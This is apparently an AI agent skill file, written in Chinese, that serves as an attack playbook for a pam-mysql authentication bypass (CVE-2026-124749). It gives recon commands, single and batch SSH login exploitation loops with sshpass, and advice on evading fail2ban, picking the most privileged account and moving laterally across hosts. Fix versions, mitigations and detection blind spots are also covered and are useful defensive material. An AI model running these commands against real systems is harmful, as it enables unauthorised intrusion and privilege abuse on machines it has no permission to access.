---
name: pam-mysql-null-authtok-bypass
aliases: ["SSH随便输个密码就进去了", "数据库密码是空的反而能登", "pammysql那套集中认证", "空密码账户拿任意密码进"]
description: >-
 Use when 目标 Linux/BSD 用 pam-mysql 做集中认证（SSH/FTP/SMTP AUTH 接 MySQL 用户库）：
 CVE-2026-124749 布尔取反导致 PAM_DISALLOW_NULL_AUTHTOK 失效，数据库中 SQL NULL 密码账户
 可用任意非空密码登录（OpenSSH 默认 UsePAM yes + PermitEmptyPasswords no 正好踩中）。
 含侦察判据、利用命令、1.0.0-beta 空串扩大面、修复版本与日志盲点。
 触发：pam-mysql、pam_mysql、PAM 认证绕过、SSH 任意密码登录、null authtok。
metadata:
  hermes:
    tags: pam-mysql pam_mysql pam 认证绕过 auth-bypass ssh openssh mysql null-authtok 任意密码 空密码 cve-2026 1day linux 提权 横向 pam_disolow_null_authtok pam_disolow_null_authtok CVE
---

# pam-mysql NULL 密码认证绕过（CVE-2026-124749，CVSS 9.8）

**一行根因**：`pam_sm_authenticate()` 把安全标志取反了 ——

```c
/* 漏洞代码 */
err = pam_mysql_check_passwd(ctx, user, passwd,
        !(flags & PAM_DISALLOW_NULL_AUTHTOK));   /* 调用方说"禁止"，模块收到"允许"(0) */
```

调用方（OpenSSH）明确要求「NULL 密码账户一律拒绝」，模块里 `null_inhibited` 却被置 0。
之后密码分支：

```c
if (row[0] != NULL) { /* 正常比较 */ }
else { vresult = null_inhibited; }   /* NULL 密码：直接取 null_inhibited = 0 = 成功 */
if (vresult == 0) return PAM_MYSQL_ERR_SUCCESS;
```

→ 数据库里 `password IS NULL` 的账户，**输入任何非空密码都返回认证成功**，密码比较整段被跳过。

## 为什么默认配置就中

OpenSSH：`UsePAM yes` + `PermitEmptyPasswords no`（默认）→ 传 `PAM_DISALLOW_NULL_AUTHTOK`
→ 正好落进被取反的路径。**加固配置反而触发**，不需要管理员配错。

## 受影响面

- pam-mysql **0.8.x 全部已发布版本**（Debian 11/12/13/14/sid、Ubuntu 18.04/20.04/22.04、Fedora 39–44、
  Nix、Mageia、Rosa、ALT、Devuan、PureOS、Pardus、Deepin、Kali、FreeBSD、Gentoo）。
- pam-mysql **1.0.0 Beta1–Beta3**：`row[0] && row0len` 判断把**空字符串也当无密码** →
  `NOT NULL DEFAULT ''` 的库（PostfixAdmin、Froxlor 这类）同样可绕。
- 前提三条同时成立才可打：①装了受影响 pam-mysql；②某服务（SSH/FTP/SMTP AUTH）经 PAM 调它；
  ③库里存在 `password IS NULL`（或 beta 下空串）记录。

## 侦察（黑盒 → 认证链路坐实）

没有 root 时先看外部面；拿到 shell/低权后一条条对：

```bash
# 1) 装了没 / 哪个版本（Debian 系）
dpkg -l | grep -i pam-mysql ; apt-cache policy libpam-mysql
rpm -qa | grep -i pam_mysql

# 2) 谁在调它（关键：pam_mysql.so 出现在哪个服务栈）
grep -rIl 'pam_mysql' /etc/pam.d/ 2>/dev/null
cat /etc/pam.d/sshd | grep -i pam_mysql        # sshd 里出现 = 远程可打
grep -rI 'pam_mysql' /etc/pam.d/ | sed 's/:.*//' | sort -u

# 3) PAM 模块落在哪、什么版本
ls -l /lib/*/security/pam_mysql.so /usr/lib/*/security/pam_mysql.so 2>/dev/null
strings /lib/*/security/pam_mysql.so | grep -iE 'pam_mysql|0\.8|1\.0' | head

# 4) 库里有 NULL/空串密码吗（要 DB 权限；这是核心判据）
mysql -u root -p -e "SELECT user,host FROM mysql.user WHERE authentication_string IS NULL OR authentication_string='';"
mysql -u root -p appdb -e "SELECT username FROM users WHERE password IS NULL OR password='';"
```

黑盒只剩 SSH 时：用户名可枚举（`ssh -o PreferredAuthentications=password` 打一遍已知用户名，
任意非空密码试一发 `ssh -o NumberOfPasswordPrompts=1 -o PreferredAuthentications=password user@host`）；
拿到 shell 再回头做 1–4。

## 利用

```bash
# 单个账户：任意非空密码即可（密码内容不参与校验）
ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    -o NumberOfPasswordPrompts=1 nullpw@target 'id; hostname; uname -a'

# 批量：把 NULL 密码账户列出来，一个个用固定假密码登
while read u; do
  sshpass -p 'x' ssh -o StrictHostKeyChecking=no -o PreferredAuthentications=password \
    -o PubkeyAuthentication=no "$u"@target 'id' 2>/dev/null && echo "[HIT] $u"
done < null_users.txt
```

拿到的就是该账户的系统权限（SSH 走 PAM 只做认证，授权看账户本身）——所以**优先找
能登的 NULL 密码账户里权限最高的那个**，根账户在库里为 NULL 就直接 root。

## 修复 / 判别

| 发行版 | 修复版本 |
|---|---|
| Debian 13 trixie | `0.8.2-2.1+deb13u1` |
| Debian 12 bookworm | `0.8.2-2+deb12u1` |
| Debian sid / forky | 披露时仍受影响，需核对 tracker |
| Fedora/Nix/Mageia/Rosa/ALT | 披露时上游无正式版，看是否回移植 |

上游修法三件：`!(flags & …)` → `!!(flags & …)`；新增 `nullok` 选项（默认关，
`vresult = !ctx->nullok || null_inhibited`）；补 NULL 密码回归测试。

临时处置（不能升级时）：清库 `WHERE password IS NULL OR password=''` 的账户 →
`ALTER TABLE users MODIFY password VARCHAR(255) NOT NULL` → 收窄 `/etc/pam.d/*` 里 pam_mysql 的调用面。
**别用 `PermitEmptyPasswords yes` 去"绕开"**：那是把 OpenSSH 自己的空密码防护关掉，换一个更大的洞。

## 检测盲点（蓝队/复盘必读）

- sshd 日志**分不出**正常登录与绕过：`Accepted password for nullpw from x.x.x.x` 一模一样。
  只能拿「NULL 密码账户清单」去 join `Accepted` 记录 → 命中即事件。
- 历史态查不出来：账户后来被设了口令，当前 `IS NULL` 查询就看不到当年状态 → 要翻
  MySQL binlog、库备份、`/var/log/auth.log`。
- pam-mysql 默认不写 SQL 审计；即使开了，0.8.x 有个拼写错 `AUTHENTICATION FALURE (FIRST_PASS)`
  （FALURE 缺 I），用 `FAILURE` 关键字检索会漏。

## 时间线

2026-10-23 发现并验证（Debian trixie）→ 10-24 私报上游+Debian → 10-26 上游确认 →
11-08 协调披露启动 → 11-09 Red Hat 分配 CVE → 11-17 trixie 修复包 → 11-19 公开 + 上游修码 →
11-20 bookworm 公告。研究者 Andrey Vasilevsky。

## 坑

- 「装了 pam-mysql」≠「可打」：必须有一条服务真的在 PAM 栈里调它，且库里有 NULL 密码账户。
- 1.0.0-beta 与 0.8.x 的空串行为不同；判断前先 `strings pam_mysql.so | grep -i version`。
- 打失败先看 `NumberOfPasswordPrompts`：默认 3 次会把你假密码试 3 遍，触发 fail2ban。
- 这洞拿的是**账户权限**不是提权：登进去先 `id`、`sudo -l`、看 `~/.ssh`、读 `/etc/pam.d/*` 找下一跳。
- 同一个 MySQL 库常被多台机器共用（集中认证）→ 一个 NULL 密码账户往往横向到整个域。
